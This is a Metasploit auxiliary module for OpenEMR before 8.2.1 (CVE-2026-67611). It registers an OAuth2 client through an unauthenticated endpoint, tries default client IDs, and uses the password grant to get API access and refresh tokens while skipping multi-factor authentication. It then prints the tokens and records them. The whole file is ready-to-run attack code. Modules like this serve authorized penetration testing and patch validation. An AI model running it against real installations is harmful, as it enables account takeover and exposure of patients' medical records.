class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.2.1 OAuth2 Password Grant MFA Bypass',
        'Description'    => %q{
          Authentication bypass via OAuth2 password grant (CWE-308) in OpenEMR
          prior to 8.2.1 (CVE-2026-67611). An attacker with valid credentials can
          bypass multi-factor authentication by registering an OAuth2 client through
          the unauthenticated dynamic registration endpoint, then using the OAuth2
          password grant to exchange credentials for an API access token. This skips
          the normal web login flow and any enforced MFA.
        },
        'Author'         => [
          'Rezwanul Haque',
          'AMENDER'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-67611']
        ],
        'DisclosureDate' => 'Aug 03, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('CLIENT_NAME', [false, 'OAuth2 client name for registration', 'msf_oauth2_client'])
      ]
    )
  end

  def run
    site = datastore['SITE']
    username = datastore['USERNAME']
    password = datastore['PASSWORD']

    print_status("Target: #{full_uri}")
    print_status("Site: #{site}")
    print_status("Username: #{username}")

    # Step 1: Fetch SMART configuration (optional)
    print_status('Step 1: Fetching SMART configuration...')
    fetch_smart_config

    # Step 2: Register dynamic OAuth2 client
    print_status('Step 2: Registering dynamic OAuth2 client...')
    client_id, client_secret = register_oauth2_client(site)

    if client_id.nil? || client_id.empty?
      print_warning('Dynamic registration failed, trying default client IDs...')
      client_id, token_data = try_default_clients(site, username, password)

      if token_data && token_data['access_token']
        print_good("Found working client_id: #{client_id}")
        report_access_token(token_data, username)
        return
      end

      if client_id.nil? || client_id.empty?
        print_error('Could not register or find a valid OAuth2 client')
        return
      end
    else
      print_good("Registered client_id: #{client_id}")
      if client_secret && !client_secret.empty?
        print_good("Client secret: #{client_secret[0..19]}...")
      else
        print_status('Public client (no secret)')
      end
    end

    # Step 3: Use password grant to obtain access token (MFA bypass)
    print_status('Step 3: Using password grant to obtain access token (MFA bypass)...')
    token_data = password_grant(site, client_id, client_secret.to_s, username, password)

    if token_data.nil?
      print_error('Failed to obtain token response')
      return
    end

    access_token = token_data['access_token']
    token_type = token_data['token_type']

    if access_token && !access_token.empty?
      print_good('CONFIRMED: access_token obtained via password grant')
      print_good("Token type: #{token_type}")
      print_good("Access token (truncated): #{access_token[0..49]}...")
      print_good('CVE-2026-67611: MFA bypass successful')
      print_line
      print_good('File content:')
      print_line(JSON.pretty_generate(token_data))

      report_access_token(token_data, username)
    else
      error = token_data['error']
      error_desc = token_data['error_description']

      if error
        print_error("OAuth2 error: #{error}")
        print_error("Description: #{error_desc}") if error_desc
      else
        print_error('No access_token in response - vulnerability not confirmed')
      end
    end
  end

  def full_uri
    normalize_uri(target_uri.path)
  end

  def fetch_smart_config
    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => normalize_uri(target_uri.path, '.well-known', 'smart-configuration')
    )

    if res && res.code == 200
      begin
        config = JSON.parse(res.body)
        print_good('SMART config retrieved')
        return config
      rescue JSON::ParserError
        print_warning('Invalid JSON in SMART config response')
        return nil
      end
    else
      print_warning('SMART config not available, using default endpoints')
      return nil
    end
  rescue ::Rex::ConnectionError
    print_warning('Connection error fetching SMART config')
    return nil
  end

  def register_oauth2_client(site)
    registration_uri = normalize_uri(target_uri.path, 'oauth2', site, 'registration')

    payload = {
      'application_type'            => 'native',
      'redirect_uris'               => ['http://localhost'],
      'client_name'                 => datastore['CLIENT_NAME'],
      'token_endpoint_auth_method'  => 'client_secret_post',
      'grant_types'                 => ['password', 'refresh_token'],
      'response_types'              => ['token'],
      'scope'                       => 'openid api:oemr api:fhir'
    }

    res = send_request_cgi(
      'method'  => 'POST',
      'uri'     => registration_uri,
      'ctype'   => 'application/json',
      'data'    => payload.to_json
    )

    if res && (res.code == 200 || res.code == 201)
      begin
        data = JSON.parse(res.body)
        client_id = data['client_id']
        client_secret = data['client_secret']

        if client_id && !client_id.empty?
          return [client_id, client_secret]
        else
          print_warning('Registration succeeded but no client_id in response')
          return [nil, nil]
        end
      rescue JSON::ParserError
        print_warning('Invalid JSON in registration response')
        return [nil, nil]
      end
    else
      status = res ? res.code : 'no response'
      print_warning("Client registration failed: HTTP #{status}")
      return [nil, nil]
    end
  rescue ::Rex::ConnectionError
    print_warning('Connection error during client registration')
    return [nil, nil]
  end

  def try_default_clients(site, username, password)
    default_clients = %w[oemrtest openemr default api fhir]

    default_clients.each do |client_id|
      print_status("Trying default client_id: #{client_id}")
      token_data = password_grant(site, client_id, '', username, password)

      if token_data && token_data['access_token']
        return [client_id, token_data]
      end
    end

    [nil, nil]
  end

  def password_grant(site, client_id, client_secret, username, password)
    token_uri = normalize_uri(target_uri.path, 'oauth2', site, 'token')

    payload = {
      'grant_type' => 'password',
      'client_id'  => client_id,
      'username'   => username,
      'password'   => password,
      'user_role'  => 'users',
      'scope'      => 'openid api:oemr api:fhir'
    }

    payload['client_secret'] = client_secret if client_secret && !client_secret.empty?

    res = send_request_cgi(
      'method'  => 'POST',
      'uri'     => token_uri,
      'ctype'   => 'application/x-www-form-urlencoded',
      'vars_post' => payload
    )

    if res
      print_status("Token endpoint response status: #{res.code}")
      begin
        return JSON.parse(res.body)
      rescue JSON::ParserError
        return { 'raw_response' => res.body }
      end
    else
      print_warning('No response from token endpoint')
      return nil
    end
  rescue ::Rex::ConnectionError
    print_warning('Connection error during password grant')
    return nil
  end

  def report_access_token(token_data, username)
    access_token = token_data['access_token']
    token_type = token_data['token_type'] || 'Bearer'
    expires_in = token_data['expires_in']
    refresh_token = token_data['refresh_token']

    report_note(
      host:  rhost,
      port:  rport,
      proto: 'tcp',
      type:  'openemr.oauth2.access_token',
      data:  {
        username:      username,
        access_token:  access_token,
        token_type:    token_type,
        expires_in:    expires_in,
        refresh_token: refresh_token,
        site:          datastore['SITE']
      }
    )

    if framework.db.active
      report_vuln(
        host:  rhost,
        port:  rport,
        proto: 'tcp',
        name:  name,
        refs:  references,
        info:  "MFA bypass successful for user: #{username}"
      )
    end
  end
end